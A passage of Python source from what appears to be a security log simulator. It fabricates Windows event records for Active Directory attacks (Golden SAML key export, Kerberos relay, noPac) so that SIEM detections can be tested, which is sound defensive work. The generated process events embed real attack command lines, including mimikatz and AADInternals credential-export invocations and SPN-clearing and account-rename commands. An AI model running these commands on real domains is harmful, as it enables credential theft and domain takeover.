        actor, config, object_class=_GUID_CLASS_USER, object_dn=target_dn,
        attr_guid=_GUID_ATTR_SID_HISTORY,
        logon_id=logon_id, ts=t)))
    t += 0.01
    events.append(json.dumps(_build_4738(
        actor, config, target_username=target["username"],
        target_sid=target_sid, sam_account_name=target["username"],
        sid_history=injected_sid, logon_id=logon_id, ts=t)))
    t += random.uniform(1.0, 3.0)

    events.append(json.dumps(_build_4768(target, config,
                                         ip_override=actor.get("ip"),
                                         encryption="0x12", ts=t)))
    t += random.uniform(0.5, 1.0)
    events.append(json.dumps(_build_4689(actor, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_adfs_dkm_access(config, session_context):
    """ADFS DKM key access — the first half of a Golden SAML attack.

    Fires "ADFS DKM Key Access" (Low). The analytic description names the exact
    signal: "ADFS DKM key attribute (thumbnailphoto) access in AD container".

    Shape assumptions: the DC audit record is a 4662 read
    of the DKM container, with ObjectType and Properties both the thumbnailPhoto
    schema GUID ({8d3bca50-...}), ObjectName the DKM container DN, and
    AccessMask 0x10 (Read Property). This matches public Golden SAML detection
    content and the analytic's own wording; the published page does not list
    EventData field names, so confirm against a real DKM read before changing
    anything else if it stays silent.

    Sequence:
      1. Attacker authenticates -> DC 4624 + endpoint 4624 + 4672
      2. 4688 AADInternals / mimikatz DKM export
      3. 4662 Read Property on CN=DKM,CN=ADFS,CN=Microsoft,CN=Program Data
      4. 4689 process exit
    """
    actor = _pick_windows_user(session_context)
    if not actor:
        return None

    base_dn = _domain_dn(config)
    dkm_dn = f"CN=DKM,CN=ADFS,CN=Microsoft,CN=Program Data,{base_dn}"

    events = []
    t = time.time()
    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(actor, config,
                                             ip_override=actor.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(actor, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(actor, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         "powershell.exe -ep bypass -c \"Import-Module AADInternals; "
         "Export-AADIntADFSConfiguration\""),
        ("C:\\Users\\Public\\mimikatz.exe",
         "mimikatz.exe \"lsadump::lsa /inject /name:adfs\" \"exit\""),
    ])
    events.append(json.dumps(_build_4688(actor, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    events.append(json.dumps(_build_4662(
        actor, config,
        object_type="%" + _GUID_ATTR_THUMBNAIL_PHOTO,
        object_name=dkm_dn,
        access_mask="0x10",
        properties=f"{_GUID_ATTR_THUMBNAIL_PHOTO}\n",
        operation_type="Object Access",
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(actor, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_kerberos_relay(config, session_context):
    """KrbRelayUp-style local Kerberos relay (LDAP relay -> local SYSTEM).

    Fires "Possible Kerberos relay attack" (Low). The published shape is a
    *local network logon*: EventID 4624, LogonType 3,
    AuthenticationPackageName "Kerberos", IpAddress "127.0.0.1" and
    TargetUserSid S-1-5-21-*-500 (the built-in Administrator RID). That is the
    Sigma rule "Potential Privilege Escalation via Local Kerberos Relay over
    LDAP" (749c9f5e-b353-4b90-a9c1-05243357ca4b) and Splunk "Windows Kerberos
    Local Successful Logon" (8309c3a8-...). Both also drop IpPort 0, so the
    endpoint logon keeps a real ephemeral port, and both exclude domain
    controllers, so the target is never DC01.

    The relayed ticket is for the target box's built-in LOCAL Administrator, so
    TargetDomainName is the computer name and the SID is the machine-local
    S-1-5-21-<machine>-500, not the domain SID. The DC-side events still show
    the machine account authenticating from the attacker's address.

    Sequence:
      1. 4768 TGT for the target's machine account, requested by the attacker
      2. DC-side 4624 for that machine account
      3. 4769 TGS for cifs/<target>
      4. 4624 type 3 Kerberos on the target, source 127.0.0.1, principal the
         local Administrator (S-1-5-21-*-500)
      5. 4672 SYSTEM-equivalent privileges for that logon
      6. 4688 whoami /priv under the relayed logon
      7. 4689 process exit
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    # KrbRelayUp is a LOCAL privilege escalation: an ordinary user on their own
    # domain-joined workstation relays the machine's Kerberos auth to LDAP, writes RBCD
    # on that machine for a new machine account, then uses S4U to get a service ticket
    # as the domain Administrator to the workstation itself and starts a SYSTEM service
    # through the local SCM over Kerberos. Field values from Splunk attack_data
    # (T1558/krbrelayup, windows_kerberos_local_successful_logon, T1543.003 KrbSCM).
    host_fqdn = u.get("hostname") or _fqdn("WKS-001", config)
    host_short = host_fqdn.split(".")[0].upper()
    host_ip = u.get("ip") or "-"
    realm = _get_dns_domain(config).upper()
    admin_sid = f"{_SYNTH_DOMAIN_SID}-500"
    machine = {**u, "username": f"{host_short}$", "hostname": host_fqdn}

    events = []
    t = time.time() - random.uniform(120.0, 240.0)
    logon_id = _new_logon_id()

    chain, t, _ = _rbcd_s4u_chain(config, u, target_short=host_short, writer=machine,
                                  writer_sid=_stable_user_sid(machine["username"]),
                                  attacker_ip=host_ip, logon_id=logon_id, t=t)
    events.extend(chain)

    # The S4U ticket used against the local SCM: a Kerberos network logon from
    # loopback as the domain Administrator. No process is named (0x0 / "-"), the
    # domain is the realm FQDN, the token is elevated.
    admin = {**u, "username": "Administrator", "hostname": host_fqdn}
    admin_logon = _new_logon_id()
    rec = _build_4624(admin, config, logon_type=3, auth_pkg=_KRB_PACKAGE,
                      ip_override="127.0.0.1", target_logon_id=admin_logon,
                      elevated=True, domain_override=realm,
                      target_sid_override=admin_sid, ts=t)
    events.append(_patched(rec, ProcessId="0x0", ProcessName="-", WorkstationName="-",
                           IpPort=str(random.randint(49152, 65535)),
                           TargetLinkedLogonId="0x0", ElevatedToken="%%1842",
                           TargetDomainName=realm))
    t += 0.01
    events.append(_build_4672(admin, config, logon_id=admin_logon, is_admin=True,
                              sid_override=admin_sid,
                              domain_override=_get_domain(config), ts=t))
    t += 0.02
    events.append(_build_7045(
        config, computer=host_short, service_name="KrbSCM",
        image_path=f'"C:\\Users\\{u["username"]}\\Desktop\\KrbRelayUp.exe" system 2',
        start_type=3, account="LocalSystem", installer_sid=admin_sid, ts=t))
    return [json.dumps(e) for e in events]

def _threat_spn_cleared(config, session_context):
    """Service principal names cleared from a machine account.

    Fires "SPNs cleared from a machine account" (Low) and the "for the first
    time" (Medium) variation. This is the SPN half of noPac (CVE-2021-42278),
    separated from the sAMAccountName rename so it can be exercised on its own.

    Signal coverage: the 4741 that creates the machine with its four default SPNs,
    5136 servicePrincipalName Value Deleted for each, 4662 Write Property naming the
    servicePrincipalName schema GUID, and a 4742 whose ServicePrincipalNames is
    "<value not set>" (the state-carrying event; "-" would mean unchanged).

    Sequence:
      1. Attacker authenticates -> DC 4624 + endpoint 4624 + 4672
      2. 4688 Set-ADComputer -ServicePrincipalName @{} / SetSPN -D
      3. 4741 machine created through MachineAccountQuota, default SPNs
      4. 5136 servicePrincipalName Value Deleted for each SPN
      5. 4662 Write Property (servicePrincipalName schema GUID)
      6. 4742 with ServicePrincipalNames="<value not set>"
      7. 4689 process exit
    """
    actor = _pick_windows_user(session_context)
    if not actor:
        return None

    dns_domain = _get_dns_domain(config)
    base_dn = _domain_dn(config)
    suffix = random.randint(100, 9999)
    machine_name = random.choice(["WKSTMP", "DESKTOP", "CLIENT"]) + str(suffix)
    machine_sam = f"{machine_name}$"
    machine_dn = f"CN={machine_name},CN=Computers,{base_dn}"
    machine_guid = _new_logon_guid()
    machine_sid = _stable_user_sid(machine_name)
    machine_fqdn = f"{machine_name.lower()}.{dns_domain}"
    spns = _machine_default_spns(machine_name, machine_fqdn).split("\n\t\t")

    events = []
    t = time.time()
    logon_id = _new_logon_id()
    op_corr_id = _new_logon_guid()

    events.append(json.dumps(_dc_logon_event(actor, config,
                                             ip_override=actor.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(actor, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(actor, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f"powershell.exe -ep bypass -c \"Set-ADComputer {machine_name} "
         f"-ServicePrincipalName @{{}}\""),
        ("C:\\Windows\\System32\\setspn.exe",
         f"setspn.exe -D HOST/{machine_fqdn} {machine_sam}"),
    ])
    events.append(json.dumps(_build_4688(actor, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    # noPac creates the machine with MachineAccountQuota first: the 4741 carries the
    # four default SPNs that are about to be cleared.
    events.append(json.dumps(_build_4741(
        actor, config, target_computer_name=machine_sam, target_sid=machine_sid,
        sam_account_name=machine_sam, dns_host_name=machine_fqdn,
        spns=_machine_default_spns(machine_name, machine_fqdn),
        logon_id=logon_id, ts=t)))
    t += random.uniform(1.0, 4.0)

    for spn in spns:
        events.append(json.dumps(_build_5136(
            actor, config,
            object_dn=machine_dn, object_class="computer",
            object_guid=machine_guid,
            attribute_name="servicePrincipalName", attribute_value=spn,
            attribute_syntax_oid="2.5.5.12",
            operation_type="%%14675",
            op_correlation_id=op_corr_id, logon_id=logon_id, ts=t)))
        t += 0.001

    events.append(json.dumps(_attr_change_4662(
        actor, config, object_class=_GUID_CLASS_COMPUTER, object_dn=machine_dn,
        attr_guid=_GUID_ATTR_SERVICE_PRINCIPAL,
        logon_id=logon_id, ts=t)))
    t += 0.01
    # A cleared SPN list renders as "<value not set>" in 4742 ("-" means unchanged), as
    # in the Palo Alto Networks and TrustedSec noPac write-ups. EventData holds the
    # message-table token %%1793, as 4741's LogonHours does. Only the SPN list changed.
    events.append(json.dumps(_build_4742(
        actor, config, target_computer_name=machine_sam, target_sid=machine_sid,
        sam_account_name="-", dns_host_name="-", spns="%%1793",
        uac_control="-", logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(actor, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_suspicious_sam_change(config, session_context):
    """Machine account renamed to a sAMAccountName with no trailing dollar sign.

    Fires "Suspicious sAMAccountName change" (Low); when the new name is a
    domain controller's hostname it also covers the "to DC hostname" (Medium)
    variation. The rename is the other half of noPac, and a missing trailing "$"
    is what lets the KDC resolve the principal as a user/DC rather than a
    machine account.

    Signal coverage: 5136 sAMAccountName Value Deleted/Added pair, 4662 Write
    Property naming the sAMAccountName schema GUID, and a 4742 whose
    SamAccountName field carries the new (dollar-less) name.

    Sequence:
      1. Attacker authenticates -> DC 4624 + endpoint 4624 + 4672
      2. 4688 Set-ADComputer -SamAccountName / Rename-ADObject
      3. 5136 sAMAccountName old -> new
      4. 4662 Write Property (sAMAccountName schema GUID)
      5. 4742 with the renamed SamAccountName
      6. 4768 TGT for the renamed principal
      7. 4689 process exit
    """
    actor = _pick_windows_user(session_context)
    if not actor:
        return None

    dns_domain = _get_dns_domain(config)
    base_dn = _domain_dn(config)
    suffix = random.randint(100, 9999)
    machine_name = random.choice(["WKSTMP", "DESKTOP", "CLIENT"]) + str(suffix)
    machine_sam = f"{machine_name}$"
    machine_dn = f"CN={machine_name},CN=Computers,{base_dn}"
    machine_guid = _new_logon_guid()
    machine_sid = _stable_user_sid(machine_name)
    machine_fqdn = f"{machine_name.lower()}.{dns_domain}"

    # 70% a generic dollar-less name (the base Low variation), 30% the DC's
    # hostname (the Medium "to DC hostname" variation).
    new_sam = _get_dc_short(config) if random.random() < 0.3 else machine_name

    events = []
    t = time.time()
    logon_id = _new_logon_id()
    op_corr_id = _new_logon_guid()

    events.append(json.dumps(_dc_logon_event(actor, config,
                                             ip_override=actor.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(actor, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(actor, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f"powershell.exe -ep bypass -c \"Set-ADComputer {machine_name} "
         f"-SamAccountName '{new_sam}'\""),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f"powershell.exe -ep bypass -c \"Rename-ADObject -Identity "
         f"'{machine_dn}' -NewName '{new_sam}'\""),
    ])
    events.append(json.dumps(_build_4688(actor, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    events.append(json.dumps(_build_5136(
        actor, config,
        object_dn=machine_dn, object_class="computer", object_guid=machine_guid,
        attribute_name="sAMAccountName", attribute_value=machine_sam,
        attribute_syntax_oid="2.5.5.12",
        operation_type="%%14675",
        op_correlation_id=op_corr_id, logon_id=logon_id, ts=t)))
    t += 0.001
    events.append(json.dumps(_build_5136(
        actor, config,
        object_dn=machine_dn, object_class="computer", object_guid=machine_guid,
        attribute_name="sAMAccountName", attribute_value=new_sam,
        attribute_syntax_oid="2.5.5.12",
        operation_type="%%14674",
        op_correlation_id=op_corr_id, logon_id=logon_id, ts=t)))
    t += 0.01
    events.append(json.dumps(_attr_change_4662(
        actor, config, object_class=_GUID_CLASS_COMPUTER, object_dn=machine_dn,
        attr_guid=_GUID_ATTR_SAM_ACCOUNT_NAME,
        logon_id=logon_id, ts=t)))
    t += 0.01
    events.append(json.dumps(_build_4742(
        actor, config, target_computer_name=new_sam, target_sid=machine_sid,
        sam_account_name=new_sam, dns_host_name="-",
        logon_id=logon_id, ts=t)))
    t += 0.01
    # 4781 is the event the analytic keys on: one record carrying old -> new on
    # the same object.
    events.append(json.dumps(_build_4781(
        actor, config, old_target_user_name=machine_sam,
        new_target_user_name=new_sam, target_sid=machine_sid,
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.3, 0.8)

    renamed_user = {**actor, "username": new_sam, "hostname": machine_fqdn}
    events.append(json.dumps(_build_4768(renamed_user, config,
                                         ip_override=actor.get("ip"),
                                         encryption="0x12", ts=t)))
    t += random.uniform(0.5, 1.0)
    events.append(json.dumps(_build_4689(actor, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


_THREAT_WEIGHTS = {
    "rogue_forest_trust":                3,
    "existing_trust_sid_filter_downgrade": 3,
    "dcshadow":                          3,
    "golden_ticket":                     4,
    "malicious_gpo":                     3,
    "as_rep_roasting":         8,
    "account_lockout":             5,
    "suspicious_account_lockout":  4,
    "dcsync":                      4,
    "dmsa_privesc":            3,
    "priv_group_addition":         5,
    "machine_account_to_domain_admins": 3,
    "wip_adminsdholder_acl_modification": 3,
    "wip_irregular_service_tgs":   6,
    "irregular_tgt_burst":         4,
    "sms_admins_addition":         3,
    "sms_admins_add_remove":       3,
    "wip_sccm_container_recon":    3,
    "esc4_template_modification":  3,
    "dnshostname_spoofing":        3,
    "samaccountname_spoofing":     3,
    "delegation_change":           3,
    "new_machine_delegation":      3,
    "multiple_service_tickets":    5,
    "priv_group_add_remove":       4,
    "priv_cert_request":           3,
    "suspicious_account_creation": 5,
    "mass_account_deletion":       4,
    "sensitive_password_reset": 4,
    "password_never_expires":  3,
    "default_account_enabled":     3,
    "default_account_masquerade":  3,
    # LSASS handle access is a high-signal credential-dumping path, so it is
    # weighted with the other privilege-abuse threats rather than rarely.
    "lsass_handle_access":         5,
    "account_access_removal":      3,
    "wip_mailbox_export":              3,
    "wip_mailbox_export_log_removal":  3,
    "wip_mailbox_cas_change":          3,
    "psexec_lateral":              4,
    "remote_scheduled_task":       3,
    "share_enumeration":           3,
    "malicious_service_install":   3,
    # AD CS / Kerberos / directory-attribute abuse (added 2026-11-01)
    "shadow_credentials":          3,
    "pkinit_auth":                     3,
    "sid_history_injection":       3,
    "adfs_dkm_access":             2,
    "wip_kerberos_relay":              3,
    "spn_cleared":                     3,
    "suspicious_sam_change":       3,
}

_THREAT_GENERATORS = {
    "rogue_forest_trust":               _threat_rogue_forest_trust,
    "existing_trust_sid_filter_downgrade": _threat_existing_trust_sid_filter_downgrade,
    "dcshadow":                         _threat_dcshadow,
    "golden_ticket":                    _threat_golden_ticket,
    "malicious_gpo":                    _threat_malicious_gpo,
    "as_rep_roasting":             _threat_as_rep_roasting,
    "account_lockout":                  _threat_account_lockout,
    "suspicious_account_lockout":       _threat_suspicious_account_lockout,
    "dcsync":                           _threat_dcsync,
    "dmsa_privesc":                 _threat_dmsa_privesc,
    "priv_group_addition":              _threat_priv_group_addition,
    "machine_account_to_domain_admins": _threat_machine_account_to_domain_admins,
    "wip_adminsdholder_acl_modification": _threat_adminsdholder_acl_modification,
    "wip_irregular_service_tgs":        _threat_irregular_service_tgs,
    "irregular_tgt_burst":              _threat_irregular_tgt_burst,
    "sms_admins_addition":              _threat_sms_admins_addition,
    "sms_admins_add_remove":            _threat_sms_admins_add_remove,
    "wip_sccm_container_recon":         _threat_sccm_container_recon,
    "esc4_template_modification":       _threat_esc4_template_modification,
    "dnshostname_spoofing":             _threat_dnshostname_spoofing,
    "samaccountname_spoofing":          _threat_samaccountname_spoofing,
    "delegation_change":                _threat_delegation_change,
    "new_machine_delegation":           _threat_new_machine_delegation,
    "multiple_service_tickets":         _threat_multiple_service_tickets,
    "priv_group_add_remove":            _threat_priv_group_add_remove,
    "priv_cert_request":                _threat_priv_cert_request,
    "suspicious_account_creation":      _threat_suspicious_account_creation,
    "mass_account_deletion":            _threat_mass_account_deletion,
    "sensitive_password_reset":     _threat_sensitive_password_reset,
    "password_never_expires":       _threat_password_never_expires,
    "default_account_enabled":          _threat_default_account_enabled,
    "default_account_masquerade":       _threat_default_account_masquerade,
    "lsass_handle_access":              _threat_lsass_handle_access,
    "account_access_removal":           _threat_account_access_removal,
    "wip_mailbox_export":                   _threat_mailbox_export,
    "wip_mailbox_export_log_removal":       _threat_mailbox_export_log_removal,
    "wip_mailbox_cas_change":               _threat_mailbox_cas_change,
    "psexec_lateral":                   _threat_psexec_lateral,
    "remote_scheduled_task":            _threat_remote_scheduled_task,
    "share_enumeration":                _threat_share_enumeration,
    "malicious_service_install":        _threat_malicious_service_install,
    "shadow_credentials":               _threat_shadow_credentials,
    "pkinit_auth":                          _threat_pkinit_auth,
    "sid_history_injection":            _threat_sid_history_injection,
    "adfs_dkm_access":                  _threat_adfs_dkm_access,
    "wip_kerberos_relay":                   _threat_kerberos_relay,
    "spn_cleared":                          _threat_spn_cleared,
    "suspicious_sam_change":            _threat_suspicious_sam_change,
}
_THREAT_GENERATORS = {k: _ending_by_now(v) for k, v in _THREAT_GENERATORS.items()}


# Threat -> the XSIAM analytics alert it is built to trigger. Only these threats are
# offered for on-demand firing (dashboard / MCP / CLI, via modules/threat_catalog.py);
# every threat still runs in long-running sessions. Names are the XSIAM alert names,
# mapped against the Cortex "Windows Event Collector" analytics list.
ANALYTIC_ALERTS = {
    # Unmapped (background only): lsass_handle_access and account_access_removal (no
    # Windows Event Collector analytic; LSASS access is an XDR-agent detection), and
    # wip_irregular_service_tgs -- it only ever raises the weak-encryption alert that
    # multiple_service_tickets owns; irregular_tgt_burst covers its intended target.
    # Also unmapped: psexec_lateral, remote_scheduled_task, share_enumeration and
    # malicious_service_install -- no WEC analytic reads 4698/7045/5140/5145.
    "as_rep_roasting":             "An excessive number of TGT requests were sent for users that do not require Kerberos pre-authentication",
    "account_lockout":             "Multiple user accounts failed login due to account lockouts",
    "suspicious_account_lockout":  "Excessive account lockouts on suspicious users",
    "dcsync":                      "Possible DCSync by an unusual user",
    "dmsa_privesc":                "Possible Privilege Escalation using Delegated MSA account attempt",
    "priv_group_addition":         "User added to a Windows privileged group",
    "machine_account_to_domain_admins": "Machine account was added to a domain admins group",
    "wip_adminsdholder_acl_modification": "Suspicious modification of the AdminSDHolder's ACL",
    "irregular_tgt_burst":         "A user sent an excessive number of TGT requests to irregular services",
    "sms_admins_addition":         "User added to the SMS Admins local group",
    "sms_admins_add_remove":       "User added to the SMS Admins group and removed",
    "wip_sccm_container_recon":    "Suspicious access of the System Management Container",
    "esc4_template_modification":  "Certificate template was updated with a misconfiguration configuration",
    "dnshostname_spoofing":        "Suspicious dNSHostName attribute change to DC name",
    "samaccountname_spoofing":     "Service ticket request with a spoofed sAMAccountName",
    "delegation_change":           "User account delegation to KRBTGT",
    "new_machine_delegation":      "A new machine attempted Kerberos delegation",
    "multiple_service_tickets":    "Abnormal issuance of weakly encrypted service tickets to a user",
    "priv_group_add_remove":       "Rare privileged group addition and removal",
    "priv_cert_request":          "Suspicious privileged certificate request via certificate template",
    "suspicious_account_creation": "Suspicious hidden user created",
    "mass_account_deletion":       "A user deleted multiple users for the first time",
    "sensitive_password_reset":    "Sensitive account password reset attempt for the first time",
    "password_never_expires":  "A sensitive account was modified to password never expires",
    "default_account_enabled":     "A user enabled the Windows DefaultAccount",
    "default_account_masquerade":  "Masquerading as a default local account",
    # WIP (2026-11-10): the three mailbox detectors ingest on 4104, 4688 and the
    # native MSExchange Management channel but raised no alert after 3 probe
    # batches each. See docs/modules/windows.md "Live verification".
    "wip_mailbox_export":              "PowerShell used to export mailbox contents",  # WIP
    "wip_mailbox_export_log_removal":  "PowerShell used to remove mailbox export request logs",  # WIP
    "wip_mailbox_cas_change":          "Mailbox Client Access Setting (CAS) changed",  # WIP
    # AD CS / Kerberos / directory-attribute abuse (added 2026-11-01).
    # The primary name is the Low+ variation the generator is built to raise;
    # the base Informational name and any sibling variation are in SECONDARY.
    "shadow_credentials":          "Possible shadow credentials addition",
    "pkinit_auth":                     "Suspicious PKINIT TGT authentication request",
    "sid_history_injection":       "Suspicious SID History Addition",
    "adfs_dkm_access":             "ADFS DKM Key Access",
    "wip_kerberos_relay":              "Possible Kerberos relay attack",  # WIP
    "spn_cleared":                     "SPNs cleared from a machine account for the first time",
    "suspicious_sam_change":       "Suspicious sAMAccountName change",
}

# Further analytics a threat's events are built to satisfy, beyond its ANALYTIC_ALERTS
# entry. Coverage reporting reads these (the on-demand label uses the primary only).
ANALYTIC_ALERTS_SECONDARY = {
    "suspicious_account_creation": [
        "Short-lived user account",                         # 1-3 of the accounts deleted
        "Multiple suspicious user accounts were created",
        "Suspicious domain user account creation",
        "Local user account creation",
    ],
    # The noPac generators were already emitting every shape these analytics
    # need; they were simply never declared, so coverage counted them as gaps.
    "samaccountname_spoofing": [
        "TGT request with a spoofed sAMAccountName - Event log",
        "Suspicious sAMAccountName change",
        "Suspicious sAMAccountName change to DC hostname",
        "SPNs cleared from a machine account",
        "SPNs cleared from a machine account for the first time",
    ],
    "dnshostname_spoofing": [
        "Suspicious account attribute modification that matches that of another account",
        "Suspicious account attribute modification that matches that of a sensitive machine account",
    ],
    "multiple_service_tickets": [
        "A user requested multiple service tickets",
        "Abnormal issuance of service tickets to a user",
    ],
    "shadow_credentials": [
        "Key credential attribute modification",
        "Key credential attribute addition",
        "PKINIT TGT authentication request",
        "Suspicious PKINIT TGT authentication request",
        "Abnormal PKINIT TGT authentication request",
    ],
    "pkinit_auth": [
        "PKINIT TGT authentication request",
        "Abnormal PKINIT TGT authentication request",
    ],
    "sid_history_injection": [
        "User added SID History to an account",
    ],
    "spn_cleared": [
        "SPNs cleared from a machine account",
    ],
    "suspicious_sam_change": [
        "Suspicious sAMAccountName change",
    ],
    # The KrbRelayUp chain's RBCD step is a new machine performing S4U2Proxy.
    "wip_kerberos_relay": [
        "A new machine attempted Kerberos delegation",
    ],
}

# LogSim correlation rules (XSIAM imports) one fire of the threat raises, checked 2026-12-18
# against a generated fire and the rule's threshold. Read by threat_catalog (on-demand
# targets) and attack_tags (the storyboard lights each rule's mitre_defs).
CORRELATION_RULES = {
    "suspicious_account_creation": ["New Active Directory User Created"],
}

def get_threat_names():
    """Expose named threats to the dashboard / CLI 'fire threat' mode."""
    return list(_THREAT_GENERATORS.keys())


def _select_threat(config, session_context):
    """Pick and run a threat generator according to config weights."""
    cfg_mix = _cf(config).get("event_mix", {}).get("threat", {})
    weights = {k: cfg_mix.get(k, v) for k, v in _THREAT_WEIGHTS.items()}
    choice = random.choices(list(weights.keys()), weights=list(weights.values()), k=1)[0]
    fn = _THREAT_GENERATORS[choice]
    result = fn(config, session_context)
    if result is None:
        result = _threat_account_lockout(config, session_context)
    return (result, choice) if result is not None else (None, None)


# Scenario-event dispatch (used by log_simulator.py attack scenarios)

def _generate_scenario_event(scenario_event, config, context):
    """Scenario events let the top-level orchestrator request a specific
    event shape from this module (e.g. "LOGIN_SUCCESS", "LOGIN_FAILURE").
    """
    session_context = (context or {}).get("session_context")
    user = None
    # Direct pinned identity (XDR-orchestrated events): a bring-your-own box user
    # that is NOT in session_context. Build the user dict straight from context so
    # the event carries the EXACT box identity (e.g. a 4624 type-3 IP<->user
    # binding), never a random session user. Only taken when 'user' is a string and
    # no session-based 'user_identity' was given, so existing scenarios/ambient
    # generation are unaffected.
    if context and context.get("user") and not context.get("user_identity"):
        user = {
            "username": context["user"],
            "hostname": context.get("hostname") or context.get("computer") or "WORKSTATION",
            "ip": context.get("src_ip"),
        }
    if user is None and context and context.get("user_identity"):
        user = get_user_by_name(session_context, context["user_identity"])
    if user is None:
        user = _pick_windows_user(session_context)
    if user is None:
        return None

    ev = scenario_event.upper()
    ev = _RENAMED_THREATS.get(ev, ev)
    if ev in ("LOGIN", "LOGIN_SUCCESS"):
        return json.dumps(_build_4624(user, config, logon_type=2, auth_pkg=_NEG_PACKAGE)), "login_success"
    if ev in ("NETWORK_LOGON", "WORKSTATION_LOGON"):
        # Type-3 network logon carrying an explicit source IP — used as an IP↔user
        # binding so IP-keyed detections (DNS/SMB) can join to resolve the user.
        _bind_ip = (context or {}).get("src_ip") or user.get("ip")
        # For an orchestrated pinned identity on a LOCAL (non-domain) box, set the
        # logon domain to the box's own name so the identity matches the endpoint's
        # local account (XSIAM applies no user normalization across domains).
        _dom = None
        if (context or {}).get("user") and not (context or {}).get("user_identity"):
            _dom = ((user.get("hostname") or "").split(".")[0] or None)
            if _dom:
                _dom = _dom.upper()
        return json.dumps(_build_4624(user, config, logon_type=3, ip_override=_bind_ip,
                                      domain_override=_dom)), "network_logon"
    if ev in ("SERVICE_INSTALL", "IMPLANT_SERVICE"):
        # 4697 – a service was installed on the victim host (malware persistence).
        # The SCM's System-channel 7045 accompanies it, with the same name and image.
        _host = (context or {}).get("hostname") or user.get("hostname")
        _sec = _build_4697(config, computer=_host,
                           service_name=(context or {}).get("service_name"),
                           service_file=(context or {}).get("service_file"))
        _ed = _sec["event_data"]
        return [json.dumps(_sec),
                json.dumps(_build_7045(config, computer=_host, service_name=_ed["ServiceName"],
                                       image_path=_ed["ServiceFileName"],
                                       start_type=int(_ed["ServiceStartType"])))], "service_install"
    if ev in ("PROCESS_TREE", "MALWARE_EXECUTION"):
        # A linked chain of 4688s: Office → hidden PowerShell → cmd → LOLBin.
        return _build_process_tree(user, config, c2_ip=(context or {}).get("c2_ip")), "process_tree"
    if ev in ("CLEAR_LOGS", "LOG_CLEARED"):
        # 1102 – the Security audit log was cleared (anti-forensics).
        return json.dumps(_build_1102(user, config)), "log_cleared"
    if ev in ("LOGIN_FAILURE", "LOGIN_FAILED"):
        return json.dumps(_build_4625(user, config, logon_type=2,
                                      status="0xC000006D", sub_status="0xC000006A")), "login_failure"
    if ev == "LOGOFF":
        session = _pop_open_session(user["hostname"], user["username"])
        if not session:
            return None
        return json.dumps(_build_4634(session, config)), "logoff"
    if ev == "LOCKOUT":
        return json.dumps(_build_4740(user, config, source_workstation=user["hostname"])), "lockout"
    if ev == "KERBEROS_TGT":
        return json.dumps(_build_4768(user, config)), "kerberos_tgt"
    if ev == "ACCOUNT_UNLOCK":
        return json.dumps(_build_4767(user, config,
                                      unlocked_by=user["username"])), "account_unlock"
    if ev == "ACCOUNT_DISABLE":
        target = (context or {}).get("target_user") or user["username"]
        return json.dumps(_build_4725(user, config, target_username=target,
                                      target_sid=_stable_user_sid(target))), "account_disable"
    if ev in ("LOCAL_ACCOUNT_CREATED", "ACCOUNT_CREATED"):
        # 4720 — a LOCAL account was created on the box (XDR: net user /add). Re-logged
        # as a workstation event (Computer = the box; Target/Subject domain = the box's
        # own short name) so it aligns with the endpoint's local account rather than a
        # domain account. target_user is the exact name the real technique created.
        target = (context or {}).get("target_user")
        if not target:
            return None
        host = _fqdn(user["hostname"], config)
        short = host.split(".")[0].upper()
        sid = _local_machine_sid(host)
        return json.dumps(_rehost_to_endpoint(
            _build_4720(user, config, target_username=target, target_sid=sid,
                        new_uac_value=_UAC_NORMAL_ACCOUNT),
            host, TargetDomainName=short, SubjectDomainName=short)), "local_account_created"
    if ev in ("PRIV_GROUP_ADD", "LOCAL_GROUP_ADD"):
        # 4732 — that local account was added to the local Administrators group on the
        # box (the second half of local_account_add). Same local framing as the 4720.
        member = (context or {}).get("target_user")
        if not member:
            return None
        host = _fqdn(user["hostname"], config)
        short = host.split(".")[0].upper()
        sid = _local_machine_sid(host)
        return json.dumps(_rehost_to_endpoint(
            _build_4732(user, config, member_name=f"{short}\\{member}", member_sid=sid,
                        target_group="Administrators", target_domain="Builtin"),
